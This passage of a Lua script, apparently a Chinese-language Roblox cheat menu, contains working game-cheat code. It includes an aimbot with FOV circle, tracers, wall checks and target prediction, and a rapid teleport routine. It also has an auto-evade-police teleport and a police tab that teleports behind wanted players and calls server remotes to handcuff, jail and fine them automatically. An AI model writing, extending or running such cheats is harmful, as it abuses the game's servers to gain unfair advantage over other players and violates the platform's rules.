        Crosshair.Left.To = Vector2.new(center.X - gap - crosshairSize, center.Y)
        Crosshair.Left.Color = color
        Crosshair.Left.Visible = Settings.ShowCrosshair
        Crosshair.Right.From = Vector2.new(center.X + gap, center.Y)
        Crosshair.Right.To = Vector2.new(center.X + gap + crosshairSize, center.Y)
        Crosshair.Right.Color = color
        Crosshair.Right.Visible = Settings.ShowCrosshair
        Crosshair.Center.From = Vector2.new(center.X - 2, center.Y)
        Crosshair.Center.To = Vector2.new(center.X + 2, center.Y)
        Crosshair.Center.Color = color
        Crosshair.Center.Visible = Settings.ShowCrosshair
    end

    local TraceLine = Drawing.new("Line")
    TraceLine.Visible = false
    TraceLine.Thickness = 2
    TraceLine.Color = GetColor()
    TraceLine.Transparency = 0.5

    local function UpdateTraceLine(targetPos)
        if Settings.ShowTraceLine and targetPos and Settings.Aimbot then
            local center = Vector2.new(Cam.ViewportSize.X / 2, Cam.ViewportSize.Y / 2)
            TraceLine.From = center
            TraceLine.To = Vector2.new(targetPos.X, targetPos.Y)
            TraceLine.Color = GetColor()
            TraceLine.Visible = true
        else
            TraceLine.Visible = false
        end
    end

    local function IsCorpse(character)
        local humanoid = character:FindFirstChildOfClass("Humanoid")
        if humanoid then
            if humanoid.Health <= 0 then
                return true
            end
        end
        return false
    end

    local function IsFriend(player)
        if not Settings.FriendCheck then return false end
        if player == plr then return false end
        if player.IsFriendsWith then
            return player:IsFriendsWith(plr.UserId)
        end
        return false
    end

    local function IsEnemyInCombat(player)
        if not Settings.CombatCheck then return true end
        if not player then return false end
        if player:GetAttribute("CombatMode") then return true end
        if player:GetAttribute("Pursuit") then return true end
        return false
    end

    local function IsTargetAllowed(player)
        if not Settings.OnlyPolice and not Settings.OnlyCivilian then
            return true
        end
        local team = player.Team
        if not team then return false end
        local teamName = team.Name
        if Settings.OnlyPolice and Settings.OnlyCivilian then
            return teamName == "Police" or teamName == "Civilian"
        elseif Settings.OnlyPolice then
            return teamName == "Police"
        elseif Settings.OnlyCivilian then
            return teamName == "Civilian"
        end
        return true
    end

    local PartMap = {
        ["头"] = {"Head"},
        ["胸"] = {"UpperTorso", "Torso"},
        ["左手"] = {"LeftHand", "Left Arm"},
        ["右手"] = {"RightHand", "Right Arm"},
        ["左腿"] = {"LeftFoot", "Left Leg"},
        ["右腿"] = {"RightFoot", "Right Leg"}
    }

    local function GetTargetPart(char)
        local parts = PartMap[Settings.TargetPart]
        for _, pName in ipairs(parts) do
            local p = char:FindFirstChild(pName)
            if p then return p end
        end
        return char:FindFirstChild("HumanoidRootPart")
    end

    local function IsVisible(targetPart)
        if not Settings.WallCheck then return true end
        local origin    = Cam.CFrame.Position
        local dir       = targetPart.Position - origin
        local rayParams = RaycastParams.new()
        rayParams.FilterDescendantsInstances = {plr.Character, Cam}
        rayParams.FilterType = Enum.RaycastFilterType.Exclude
        rayParams.IgnoreWater = true
        local hit = workspace:Raycast(origin, dir, rayParams)
        if hit and hit.Instance then
            if hit.Instance:IsDescendantOf(targetPart.Parent) then
                return true
            end
            return false
        end
        return true
    end

    local lastScanTime = 0
    local scanInterval = 0.5
    local cachedNPCs = {}

    local function getNPCs()
        local now = tick()
        if now - lastScanTime < scanInterval then
            return cachedNPCs
        end
        lastScanTime = now
        cachedNPCs = {}
        for _, obj in ipairs(workspace:GetDescendants()) do
            if obj:IsA("Model") and obj:FindFirstChildOfClass("Humanoid") then
                local player = Players:GetPlayerFromCharacter(obj)
                if not player and obj ~= plr.Character then
                    table.insert(cachedNPCs, obj)
                end
            end
        end
        return cachedNPCs
    end

    local function isAlive(npc)
        if not Settings.CheckCorpses then return true end
        local humanoid = npc:FindFirstChildOfClass("Humanoid")
        return humanoid and humanoid.Health > 0
    end

    local npcPartMap = {
        ["头"] = "Head",
        ["胸"] = "UpperTorso",
        ["左手"] = "LeftHand",
        ["右手"] = "RightHand",
        ["左腿"] = "LeftFoot",
        ["右腿"] = "RightFoot"
    }

    local function getAimPart(npc)
        local partName = npcPartMap[Settings.TargetPart] or "Head"
        local part = npc:FindFirstChild(partName)
        if not part then
            part = npc:FindFirstChild("Head") or npc:FindFirstChild("HumanoidRootPart")
        end
        return part
    end

    local function GetNPCBestTarget()
        local bestTarget   = nil
        local bestValue    = math.huge
        local screenCenter = Vector2.new(Cam.ViewportSize.X / 2, Cam.ViewportSize.Y / 2)

        for _, npc in ipairs(getNPCs()) do
            if not isAlive(npc) then continue end

            local tPart = getAimPart(npc)
            local root  = npc:FindFirstChild("HumanoidRootPart")
            if not tPart or not root then continue end

            local pos, onScreen = Cam:WorldToViewportPoint(tPart.Position)
            if not onScreen then continue end

            local distToMouse = (Vector2.new(pos.X, pos.Y) - screenCenter).Magnitude
            if distToMouse > Settings.FOV then continue end
            if not IsVisible(tPart) then continue end

            if Settings.TargetMode == "准心最近" then
                if distToMouse < bestValue then
                    bestValue = distToMouse
                    bestTarget = {Player = nil, Part = tPart, Position = pos, IsNPC = true}
                end
            elseif Settings.TargetMode == "距离最近" then
                local distToPlayer = (plr.Character and plr.Character:FindFirstChild("HumanoidRootPart")
                    and (plr.Character.HumanoidRootPart.Position - root.Position).Magnitude) or math.huge
                if distToPlayer < bestValue then
                    bestValue = distToPlayer
                    bestTarget = {Player = nil, Part = tPart, Position = pos, IsNPC = true}
                end
            elseif Settings.TargetMode == "血量最低" then
                local hum = npc:FindFirstChildOfClass("Humanoid")
                local hp = hum and hum.Health or math.huge
                if hp < bestValue then
                    bestValue = hp
                    bestTarget = {Player = nil, Part = tPart, Position = pos, IsNPC = true}
                end
            end
        end

        return bestTarget
    end

    local function GetBestTarget()
        local bestTarget   = nil
        local bestValue    = math.huge
        local screenCenter = Vector2.new(Cam.ViewportSize.X / 2, Cam.ViewportSize.Y / 2)

        for _, p in ipairs(Players:GetPlayers()) do
            if p == plr then continue end
            if Settings.FriendCheck and IsFriend(p) then continue end
            if Settings.TeamCheck and plr.Team ~= nil and p.Team == plr.Team then continue end
            if not IsTargetAllowed(p) then continue end
            if not IsEnemyInCombat(p) then continue end
            local char = p.Character
            if not char then continue end
            if Settings.CheckCorpses and IsCorpse(char) then continue end
            local hum   = char:FindFirstChildOfClass("Humanoid")
            local root  = char:FindFirstChild("HumanoidRootPart")
            local tPart = GetTargetPart(char)
            if hum and hum.Health > 0 and root and tPart then
                local pos, onScreen = Cam:WorldToViewportPoint(tPart.Position)
                if not onScreen then continue end
                local distToMouse = (Vector2.new(pos.X, pos.Y) - screenCenter).Magnitude
                if distToMouse <= Settings.FOV then
                    if not IsVisible(tPart) then continue end
                    if Settings.TargetMode == "准心最近" then
                        if distToMouse < bestValue then
                            bestValue = distToMouse
                            bestTarget = {Player = p, Part = tPart, Position = pos}
                        end
                    elseif Settings.TargetMode == "距离最近" then
                        local distToPlayer = (plr.Character and plr.Character:FindFirstChild("HumanoidRootPart")
                            and (plr.Character.HumanoidRootPart.Position - root.Position).Magnitude) or math.huge
                        if distToPlayer < bestValue then
                            bestValue = distToPlayer
                            bestTarget = {Player = p, Part = tPart, Position = pos}
                        end
                    elseif Settings.TargetMode == "血量最低" then
                        if hum.Health < bestValue then
                            bestValue = hum.Health
                            bestTarget = {Player = p, Part = tPart, Position = pos}
                        end
                    end
                end
            end
        end

        if Settings.NPCTarget then
            local npcTarget = GetNPCBestTarget()
            if npcTarget then
                if not bestTarget then
                    bestTarget = npcTarget
                else
                    if Settings.TargetMode == "准心最近" then
                        local npcDist = (Vector2.new(npcTarget.Position.X, npcTarget.Position.Y) - screenCenter).Magnitude
                        if npcDist < bestValue then
                            bestTarget = npcTarget
                        end
                    end

                end
            end
        end

        return bestTarget
    end

    RunService.RenderStepped:Connect(function(dt)
        UpdateFOV()
        UpdateCrosshair()

        if Settings.Color == "彩虹色" then
            local color = GetColor()
            FOVring.Color = color
            for _, line in pairs(Crosshair) do
                line.Color = color
            end
            TraceLine.Color = color
        end

        if Settings.Aimbot then
            local targetData = GetBestTarget()
            if targetData then
                UpdateTraceLine(targetData.Position)
                local targetPos = targetData.Part.Position
                if Settings.Prediction then
                    local velocity = targetData.Part.AssemblyLinearVelocity
                    targetPos = targetPos + (velocity * dt * 1.5)
                end
                local targetCFrame = CFrame.new(Cam.CFrame.Position, targetPos)
                if Settings.Smoothness >= 1 then
                    Cam.CFrame = targetCFrame
                else
                    Cam.CFrame = Cam.CFrame:Lerp(targetCFrame, Settings.Smoothness)
                end
            else
                TraceLine.Visible = false
            end
        else
            TraceLine.Visible = false
        end
    end)

    about:Toggle({
        Title = "开启/关闭自瞄",
        Default = false,
        Callback = function(v)
            Settings.Aimbot = v
            if not v then
                TraceLine.Visible = false
                FOVring.Visible = false
            else
                UpdateFOV()
            end
        end
    })

    about:Toggle({
        Title = "NPC自瞄",
        Default = false,
        Callback = function(v)
            Settings.NPCTarget = v
        end
    })

    about:Toggle({
        Title = "显示Fov圈",
        Default = false,
        Callback = function(v)
            Settings.ShowFOV = v
            UpdateFOV()
        end
    })

    about:Toggle({
        Title = "显示准心",
        Default = false,
        Callback = function(v)
            Settings.ShowCrosshair = v
            UpdateCrosshair()
        end
    })

    about:Toggle({
        Title = "显示追踪线",
        Default = false,
        Callback = function(v)
            Settings.ShowTraceLine = v
            if not v then
                TraceLine.Visible = false
            end
        end
    })

    about:Toggle({
        Title = "队伍检测",
        Default = false,
        Callback = function(v)
            Settings.TeamCheck = v
        end
    })

    about:Toggle({
        Title = "好友检测",
        Default = false,
        Callback = function(v)
            Settings.FriendCheck = v
        end
    })

    about:Toggle({
        Title = "活体检测",
        Default = false,
        Callback = function(v)
            Settings.CheckCorpses = v
        end
    })

    about:Toggle({
        Title = "墙壁检测",
        Default = false,
        Callback = function(v)
            Settings.WallCheck = v
        end
    })

    about:Toggle({
        Title = "预判自瞄",
        Default = false,
        Callback = function(v)
            Settings.Prediction = v
        end
    })

    about:Toggle({
        Title = "只自瞄警察",
        Default = false,
        Callback = function(v)
            Settings.OnlyPolice = v
        end
    })

    about:Toggle({
        Title = "只自瞄平民",
        Default = false,
        Callback = function(v)
            Settings.OnlyCivilian = v
        end
    })

    about:Toggle({
        Title = "战斗检测",
        Default = false,
        Callback = function(v)
            Settings.CombatCheck = v
        end
    })

    about:Dropdown({
        Title = "优先锁定模式",
        Values = {"准心最近", "距离最近", "血量最低"},
        Value = "准心最近",
        Callback = function(v)
            Settings.TargetMode = v
        end
    })

    about:Dropdown({
        Title = "瞄准身体部位",
        Values = {"头", "胸", "左手", "右手", "左腿", "右腿"},
        Value = "头",
        Callback = function(v)
            Settings.TargetPart = v
        end
    })

    about:Slider({
        Title = "Fov圈大小",
        Value = { Min = 1, Max = 500, Default = 50 },
        Callback = function(v)
            Settings.FOV = v
            UpdateFOV()
        end
    })

    about:Slider({
        Title = "自瞄平滑度",
        Value = { Min = 1, Max = 10, Default = 10 },
        Callback = function(v)
            Settings.Smoothness = v / 10
        end
    })

    about:Slider({
        Title = "Fov圈厚度",
        Value = { Min = 1, Max = 5, Default = 2 },
        Callback = function(v)
            Settings.FOVThickness = v
            UpdateFOV()
        end
    })

    about:Dropdown({
        Title = "颜色选择",
        Values = {"红色", "黄色", "绿色", "蓝色", "紫色", "白色", "黑色", "彩虹色"},
        Value = "红色",
        Callback = function(v)
            Settings.Color = v
            UpdateFOV()
            UpdateCrosshair()
            if Settings.ShowTraceLine then
                TraceLine.Color = GetColor()
            end
        end
    })
end)

local about = DS:Tab({ Title = "逃犯", Icon = "cnm" })
run = function(func) func() end

run(function()
    local Players     = game:GetService("Players")
    local RunService  = game:GetService("RunService")
    local LocalPlayer = Players.LocalPlayer

    if _G.FlyTo then return end

    local flightConfig = {
        active      = false,
        speed       = 100000,
        maxStepSize = 100,
        hrp         = nil,
        hum         = nil,
        connection  = nil,
    }

    local function stopFly()
        flightConfig.active = false
        if flightConfig.connection then
            flightConfig.connection:Disconnect()
            flightConfig.connection = nil
        end
        local char = LocalPlayer.Character
        local hum  = char and char:FindFirstChildOfClass("Humanoid")
        if hum then
            pcall(function()
                hum:ChangeState(Enum.HumanoidStateType.Running)
                hum.PlatformStand = false
            end)
        end
    end

    local function startFlyTo(targetPos)
        if flightConfig.active then
            stopFly()
        end
        local char = LocalPlayer.Character
        if not char then return end
        local hrp = char:FindFirstChild("HumanoidRootPart")
        local hum = char:FindFirstChildOfClass("Humanoid")
        if not hrp or not hum then return end

        flightConfig.hrp = hrp
        flightConfig.hum = hum
        flightConfig.active = true
        hum.PlatformStand = true

        flightConfig.connection = RunService.Heartbeat:Connect(function()
            if not flightConfig.active then return end
            if not hrp or not hrp.Parent then
                stopFly()
                return
            end
            local currentPos = hrp.Position
            local remaining  = targetPos - currentPos
            local distance   = remaining.Magnitude
            if distance < 2 then
                hrp.CFrame = CFrame.new(targetPos) * hrp.CFrame.Rotation
                hrp.Velocity = Vector3.zero
                stopFly()
                return
            end
            local moveDir = remaining.Unit
            local stepLen = math.min(flightConfig.speed * (1 / 60), distance)
            local steps   = math.max(1, math.ceil(stepLen / flightConfig.maxStepSize))
            local stepVec = (moveDir * stepLen) / steps
            for i = 1, steps do
                if not flightConfig.active then break end
                currentPos = currentPos + stepVec
                hrp.CFrame = CFrame.new(currentPos) * hrp.CFrame.Rotation
                hrp.Velocity = Vector3.zero
            end
        end)
    end

    _G.FlyTo = startFlyTo
    _G.StopFly = stopFly
end)

run(function()
    local autoAvoidEnabled = false
    local detectionRange   = 30
    local teleportDistance = 50

    local function findSafePosition(currentPos)
        local direction = Vector3.new(math.random(-100,100), 0, math.random(-100,100)).Unit
        return currentPos + (direction * teleportDistance)
    end

    local function getPlayerRoot(player)
        local char = player.Character
        if not char then return nil end
        return char:FindFirstChild("HumanoidRootPart") or char.PrimaryPart
    end

    local function checkPolice()
        if not autoAvoidEnabled then return end
        local player    = game.Players.LocalPlayer
        local character = player.Character
        if not character then return end
        local humanoidRootPart = character:FindFirstChild("HumanoidRootPart")
        if not humanoidRootPart then return end
        for _, otherPlayer in ipairs(game.Players:GetPlayers()) do
            if otherPlayer ~= player then
                local team = otherPlayer.Team
                if team and team.Name == "Police" then
                    local targetRoot = getPlayerRoot(otherPlayer)
                    if targetRoot then
                        local distance = (humanoidRootPart.Position - targetRoot.Position).Magnitude
                        if distance < detectionRange then
                            if _G.FlyTo then
                                _G.FlyTo(findSafePosition(humanoidRootPart.Position))
                            else
                                humanoidRootPart.CFrame = CFrame.new(findSafePosition(humanoidRootPart.Position))
                            end
                            return
                        end
                    end
                end
            end
        end
    end

    about:Toggle({
        Title = "自动躲警察",
        Default = false,
        Callback = function(state)
            autoAvoidEnabled = state
            WindUI:Notify({ Title = "自动躲警察", Content = state and "已开启" or "已关闭", Duration = 2 })
        end
    })
    about:Slider({
        Title = "检测范围",
        Value = { Min = 5, Max = 200, Default = 30 },
        Callback = function(value)
            detectionRange = value
        end
    })
    about:Slider({
        Title = "传送距离",
        Value = { Min = 10, Max = 250, Default = 50 },
        Callback = function(value)
            teleportDistance = value
        end
    })
    task.spawn(function()
        while task.wait(0.1) do
            checkPolice()
        end
    end)
end)
local PoliceTab = DS:Tab({ Title = "警察", Icon = "handcuffs" })
run = function(func) func() end

run(function()
    local Players     = game:GetService("Players")
    local RunService  = game:GetService("RunService")
    local LocalPlayer = Players.LocalPlayer

    local flightConfig = {
        active      = false,
        speed       = 100000,
        maxStepSize = 100,
        hrp         = nil,
        hum         = nil,
        connection  = nil,
    }

    local function stopFly()
        flightConfig.active = false
        if flightConfig.connection then
            flightConfig.connection:Disconnect()
            flightConfig.connection = nil
        end
        local char = LocalPlayer.Character
        local hum  = char and char:FindFirstChildOfClass("Humanoid")
        if hum then
            pcall(function()
                hum:ChangeState(Enum.HumanoidStateType.Running)
                hum.PlatformStand = false
            end)
        end
    end

    local function startFlyTo(targetPos)
        if flightConfig.active then
            stopFly()
        end
        local char = LocalPlayer.Character
        if not char then return end
        local hrp = char:FindFirstChild("HumanoidRootPart")
        local hum = char:FindFirstChildOfClass("Humanoid")
        if not hrp or not hum then return end

        flightConfig.hrp = hrp
        flightConfig.hum = hum
        flightConfig.active = true
        hum.PlatformStand = true

        flightConfig.connection = RunService.Heartbeat:Connect(function()
            if not flightConfig.active then return end
            if not hrp or not hrp.Parent then
                stopFly()
                return
            end

            local currentPos = hrp.Position
            local remaining  = targetPos - currentPos
            local distance   = remaining.Magnitude

            if distance < 2 then
                hrp.CFrame = CFrame.new(targetPos) * hrp.CFrame.Rotation
                hrp.Velocity = Vector3.zero
                stopFly()
                return
            end

            local moveDir = remaining.Unit
            local stepLen = math.min(flightConfig.speed * (1 / 60), distance)

            local steps   = math.max(1, math.ceil(stepLen / flightConfig.maxStepSize))
            local stepVec = (moveDir * stepLen) / steps

            for i = 1, steps do
                if not flightConfig.active then break end
                currentPos = currentPos + stepVec
                hrp.CFrame = CFrame.new(currentPos) * hrp.CFrame.Rotation
                hrp.Velocity = Vector3.zero
            end
        end)
    end

    _G.FlyTo = startFlyTo
    _G.StopFly = stopFly
end)

run(function()
    local Players           = game:GetService("Players")
    local ReplicatedStorage = game:GetService("ReplicatedStorage")
    local LocalPlayer       = Players.LocalPlayer

    local PoliceConfig = {
        Enabled          = false,
        Range            = 200,
        Delay            = 0.5,
        CombatCheck      = false,
        TeleportEnabled  = false,
        AllMapTeleport   = false,
        AllMapDelay      = 0.5,
        AutoArrest       = false,
    }

    local POLICE_STATION_POS = Vector3.new(3368.320068359375, -337.4142761230469, -428.8177185058594)
    local HANDCUFF_TIMEOUT   = 3.0
    local ARREST_TIMEOUT     = 3.0

    local WAIT_AFTER_CUFF_TP    = 0.2
    local WAIT_AFTER_ESCORT     = 0.8
    local WAIT_AFTER_TP_STATION = 0.5

    local PlayerFuncCache = nil
    local Arresting       = false

    local function getPlrPos(p)
        if not p then return nil end
        local ch = p.Character
        if ch then
            local part = ch:FindFirstChild("HumanoidRootPart")
                or ch:FindFirstChild("UpperTorso")
                or ch:FindFirstChild("Torso")
                or ch:FindFirstChild("Head")
            if part and part.Position.Magnitude > 1 then
                return part.Position
            end
        end
        local ap = p:GetAttribute("CharacterPosition")
            or p:GetAttribute("DelayedCharacterPosition")
        if ap and typeof(ap) == "Vector3" then
            return ap
        end
        return nil
    end

    local function getPlrLook(p)
        if not p or not p.Character then return nil end
        local hrp = p.Character:FindFirstChild("HumanoidRootPart")
        if hrp then return hrp.CFrame.LookVector end
        return nil
    end

    local function GetPolicePlayerFunc()
        if PlayerFuncCache then return PlayerFuncCache end
        local ok, remote = pcall(function()
            return ReplicatedStorage:WaitForChild("Remote", 3)
        end)
        if ok and remote then
            local ok2, func = pcall(function()
                return remote:WaitForChild("PlayerFunc", 3)
            end)
            if ok2 then
                PlayerFuncCache = func
                return func
            end
        end
        return nil
    end

    local function IsInCombat(player)
        if not PoliceConfig.CombatCheck then return true end
        if not player then return false end
        if player:GetAttribute("CombatMode") then return true end
        if player:GetAttribute("Pursuit") then return true end
        return false
    end

    local function IsCivilian(player)
        if not player then return false end
        local team = player.Team
        if not team then return false end
        return team.Name == "Civilian"
    end

    local function IsPrisoner(player)
        if not player or not player.Team then return false end
        return player.Team.Name == "Prisoner"
    end

    local function IsWanted(player)
        if not player then return false end
        local w = player:GetAttribute("WantedLevel")
        if w and w > 0 then return true end
        if player:GetAttribute("Pursuit") then return true end
        return false
    end

    local function IsTargetValid(player)
        if not player or player == LocalPlayer then return false end
        if not player.Parent then return false end
        if not IsWanted(player) then return false end
        if not IsCivilian(player) then return false end
        return getPlrPos(player) ~= nil
    end

    local function GetNearestWantedPlayer(range)
        local myPos = getPlrPos(LocalPlayer)
        if not myPos then return nil end
        local nearest, nearestDist = nil, range
        for _, plr in ipairs(Players:GetPlayers()) do
            if IsTargetValid(plr) then
                local p = getPlrPos(plr)
                local d = (p - myPos).Magnitude
                if d < nearestDist then
                    nearestDist, nearest = d, plr
                end
            end
        end
        return nearest
    end

    local function GetNearestWantedPlayerAllMap()
        local myPos = getPlrPos(LocalPlayer)
        if not myPos then return nil end
        local best, bestDist = nil, math.huge
        for _, plr in ipairs(Players:GetPlayers()) do
            if IsTargetValid(plr) then
                local p = getPlrPos(plr)
                local d = (p - myPos).Magnitude
                if d < bestDist then
                    bestDist, best = d, plr
                end
            end
        end
        return best
    end

    local function TeleportBehindPlayer(target)
        local targetPos = getPlrPos(target)
        if not targetPos then return end
        local look = getPlrLook(target)
        local dest
        if look then
            dest = targetPos - look * 3 + Vector3.new(0, 1, 0)
        else
            dest = targetPos + Vector3.new(0, 1, 0)
        end
        _G.FlyTo(dest)
    end

    local function TeleportToPos(pos)
        _G.FlyTo(pos)
    end

    local function TryHandcuff(pf, plr)
        if not pf or not plr then return end
        pcall(function()
            pf:InvokeServer("handcuff", plr, false)
        end)
    end

    local function DoAutoArrest(target)
        if not target then return false end
        local pf = GetPolicePlayerFunc()
        if not pf then return false end

        Arresting = true

        pcall(function()
            pf:InvokeServer("escortPlayer", "Arrested", target)
        end)
        task.wait(WAIT_AFTER_ESCORT)

        TeleportToPos(POLICE_STATION_POS)
        task.wait(WAIT_AFTER_TP_STATION)

        pcall(function()
            pf:InvokeServer("arrestClient", "jailArrestedPlayer", { ["player"] = target })
        end)

        local t = 0
        while t < ARREST_TIMEOUT do
            if IsPrisoner(target) then break end
            task.wait(0.1)
            t = t + 0.1
        end

        Arresting = false
        return IsPrisoner(target)
    end

    local function TeleportUntilCuffed(pickFunc, pf)
        local target = pickFunc()
        if not target then return false end

        local sentAt = nil
        local cuffed = false

        while (PoliceConfig.TeleportEnabled or PoliceConfig.AllMapTeleport) do
            if not target.Parent then return false end
            if not sentAt and not IsWanted(target) then return false end

            if sentAt and not IsWanted(target) then
                cuffed = true
                break
            end

            if sentAt and (os.clock() - sentAt) >= HANDCUFF_TIMEOUT then
                return false
            end

            TeleportBehindPlayer(target)

            if pf and not sentAt then
                TryHandcuff(pf, target)
                sentAt = os.clock()
            end
            task.wait()
        end

        if not cuffed then return false end

        TeleportBehindPlayer(target)
        task.wait(WAIT_AFTER_CUFF_TP)

        if PoliceConfig.AutoArrest then
            while Arresting do task.wait(0.1) end
            DoAutoArrest(target)
        end

        return true
    end

    local loopThread = nil

    local function startLoop()
        if loopThread then return end
        loopThread = task.spawn(function()
            while true do
                if PoliceConfig.Enabled then
                    local pf = GetPolicePlayerFunc()

                    if pf and not Arresting then
                        local myPos = getPlrPos(LocalPlayer)
                        if myPos then
                            for _, plr in ipairs(Players:GetPlayers()) do
                                if plr ~= LocalPlayer and IsInCombat(plr) and IsWanted(plr) and IsCivilian(plr) then
                                    local p = getPlrPos(plr)
                                    if p and (p - myPos).Magnitude <= PoliceConfig.Range then
                                        TryHandcuff(pf, plr)
                                    end
                                end
                            end
                        end
                    end

                    if PoliceConfig.AllMapTeleport then
                        local target = GetNearestWantedPlayerAllMap()
                        local done = TeleportUntilCuffed(function() return target end, pf)
                        if done and target then task.wait(PoliceConfig.AllMapDelay) end
                    elseif PoliceConfig.TeleportEnabled then
                        TeleportUntilCuffed(function()
                            return GetNearestWantedPlayer(PoliceConfig.Range)
                        end, pf)
                    else
                        task.wait(PoliceConfig.Delay)
                    end

                else
                    task.wait(1)
                end
            end
        end)
    end

    local function stopLoop()
        Arresting = false
        if loopThread then
            task.cancel(loopThread)
            loopThread = nil
        end
        if _G.StopFly then pcall(_G.StopFly) end
    end

    PoliceTab:Toggle({
        Title = "自动铐",
        Default = false,
        Callback = function(state)
            PoliceConfig.Enabled = state
            if state then startLoop() else stopLoop() end
            WindUI:Notify({
                Title = "DC",
                Content = state and "自动铐已开启" or "自动铐已关闭",
                Duration = 2
            })
        end
    })

    PoliceTab:Toggle({
        Title = "自动传送",
        Default = false,
        Callback = function(state)
            PoliceConfig.TeleportEnabled = state
        end
    })

    PoliceTab:Toggle({
        Title = "全图传送",
        Default = false,
        Callback = function(state)
            PoliceConfig.AllMapTeleport = state
        end
    })

    PoliceTab:Toggle({
        Title = "自动逮捕",
        Default = false,
        Callback = function(state)
            PoliceConfig.AutoArrest = state
        end
    })

    PoliceTab:Toggle({
        Title = "战斗检测",
        Default = false,
        Callback = function(state)
            PoliceConfig.CombatCheck = state
        end
    })

    PoliceTab:Slider({
        Title = "范围",
        Value = { Min = 10, Max = 1000, Default = 200 },
        Step = 5,
        Callback = function(value)
            PoliceConfig.Range = value
        end
    })

    PoliceTab:Slider({
        Title = "间隔",
        Value = { Min = 0.1, Max = 3, Default = 0.5 },
        Step = 0.1,
        Callback = function(value)
            PoliceConfig.Delay = value
        end
    })

    PoliceTab:Slider({
        Title = "全图传送间隔",
        Value = { Min = 0.1, Max = 5, Default = 0.5 },
        Step = 0.1,
        Callback = function(value)
            PoliceConfig.AllMapDelay = value
        end
    })
end)

    PoliceTab:Divider({ Title = "自动贴罚单" })
run = function(func) func() end
run(function()
    local Players           = game:GetService("Players")
    local ReplicatedStorage = game:GetService("ReplicatedStorage")
    local LocalPlayer = Players.LocalPlayer
    local PlayerFunc  = nil
    local remote = ReplicatedStorage:FindFirstChild(S_REMOTE)
    if remote then
        PlayerFunc = remote:FindFirstChild(S_PF)
    end

    if not PlayerFunc then
        return
    end

    local Config = {
        Enabled = false,
        CheckInterval = 1.5,
        MaxDistance = 100,
        TicketCooldown = 1.5,
        NotifyResult = false,
        AllMap = false
    }

    local autoTicketCoroutine = nil

    local function processPlayerCitation(targetPlayer)
        if not targetPlayer or targetPlayer == LocalPlayer then return false end
        if not targetPlayer.Character or not targetPlayer.Character:FindFirstChild("HumanoidRootPart") then return false end
        local success1, violations = pcall(function()
            return PlayerFunc:InvokeServer("cite", targetPlayer)
        end)

        if not success1 or type(violations) ~= "table" then
            return false
        end

        local violationNames = {}
        for violationName, _ in pairs(violations) do
            table.insert(violationNames, violationName)
        end

        if #violationNames == 0 then
            return false
        end

        local success2, fineAmount = pcall(function()
            return PlayerFunc:InvokeServer("cite", violationNames)
        end)

        if not success2 or type(fineAmount) ~= "number" then
            return false
        end

        local success3, result = pcall(function()
            return PlayerFunc:InvokeServer("cite")
        end)

        if success3 and result == true then
            if Config.NotifyResult then
                WindUI:Notify({
                    Title = "罚单",
                    Content = "已向 " .. targetPlayer.Name .. " 开具罚单 $" .. tostring(fineAmount),
                    Duration = 3
                })
            end
            return true
        end

        return false
    end

    local function startAutoTicket()
        if autoTicketCoroutine then
            task.cancel(autoTicketCoroutine)
            autoTicketCoroutine = nil
        end

        autoTicketCoroutine = task.spawn(function()
            while Config.Enabled do
                if LocalPlayer.Team and LocalPlayer.Team.Name == "Police" then
                    local myRoot = LocalPlayer.Character and LocalPlayer.Character:FindFirstChild("HumanoidRootPart")
                    for _, player in ipairs(Players:GetPlayers()) do
                        if player ~= LocalPlayer then
                            local targetRoot = player.Character and player.Character:FindFirstChild("HumanoidRootPart")
                            if targetRoot then
                                local dist
                                if Config.AllMap then
                                    dist = math.huge
                                else
                                    dist = (myRoot.Position - targetRoot.Position).Magnitude
                                end
                                if dist <= Config.MaxDistance then
                                    local hasViolations = player:GetAttribute("HasViolations")
                                    if hasViolations == true or hasViolations == nil then
                                        local cited = processPlayerCitation(player)
                                        if cited then
                                            task.wait(Config.TicketCooldown)
                                        end
                                    end
                                end
                            end
                        end
                    end
                end
                task.wait(Config.CheckInterval)
            end
        end)
    end

    local function stopAutoTicket()
        if autoTicketCoroutine then
            task.cancel(autoTicketCoroutine)
            autoTicketCoroutine = nil
        end
    end

    PoliceTab:Toggle({
        Title = "自动开罚单",
        Default = false,
        Callback = function(state)
            Config.Enabled = state
            if state then
                startAutoTicket()
            else
                stopAutoTicket()
            end
        end
    })
    PoliceTab:Toggle({
        Title = "全图罚单",
        Default = false,
        Callback = function(state)
            Config.AllMap = state
        end
    })
    PoliceTab:Toggle({
        Title = "显示通知",
        Default = false,
        Callback = function(state)
            Config.NotifyResult = state
        end
    })
    PoliceTab:Slider({
        Title = "检查间隔",
        Value = { Min = 0.1, Max = 5, Default = 1.5 },
        Step = 0.1,
        Callback = function(value)
            Config.CheckInterval = value
        end
    })
    PoliceTab:Slider({
        Title = "最大距离",
        Value = { Min = 10, Max = 1000, Default = 100 },
        Step = 10,
        Callback = function(value)
            Config.MaxDistance = value
        end
    })
    PoliceTab:Slider({
        Title = "罚单冷却",
        Value = { Min = 0.1, Max = 5, Default = 1.5 },
        Step = 0.1,
        Callback = function(value)
            Config.TicketCooldown = value
        end
    })
end)

    local about = DS:Tab({ Title = "甩飞", Icon = "cnm" })
run = function(func) func() end

run(function()
    local Players     = game:GetService("Players")
    local RunService  = game:GetService("RunService")
    local LocalPlayer = Players.LocalPlayer

    if _G.FlyTo then return end

    local flightConfig = {
        active      = false,
        speed       = 100000,
        maxStepSize = 100,
        hrp         = nil,
        hum         = nil,
        connection  = nil,
    }

    local function stopFly()
        flightConfig.active = false
        if flightConfig.connection then
            flightConfig.connection:Disconnect()
            flightConfig.connection = nil
        end
        local char = LocalPlayer.Character
        local hum  = char and char:FindFirstChildOfClass("Humanoid")
        if hum then
            pcall(function()
                hum:ChangeState(Enum.HumanoidStateType.Running)
                hum.PlatformStand = false
            end)
        end
    end

    local function startFlyTo(targetPos)
        if flightConfig.active then
            stopFly()
        end
        local char = LocalPlayer.Character
        if not char then return end
        local hrp = char:FindFirstChild("HumanoidRootPart")
        local hum = char:FindFirstChildOfClass("Humanoid")
        if not hrp or not hum then return end

        flightConfig.hrp = hrp
        flightConfig.hum = hum
        flightConfig.active = true
        hum.PlatformStand = true

        flightConfig.connection = RunService.Heartbeat:Connect(function()
            if not flightConfig.active then return end
            if not hrp or not hrp.Parent then
                stopFly()
                return
            end
            local currentPos = hrp.Position
            local remaining  = targetPos - currentPos
            local distance   = remaining.Magnitude
            if distance < 2 then
                hrp.CFrame = CFrame.new(targetPos) * hrp.CFrame.Rotation
                hrp.Velocity = Vector3.zero
                stopFly()
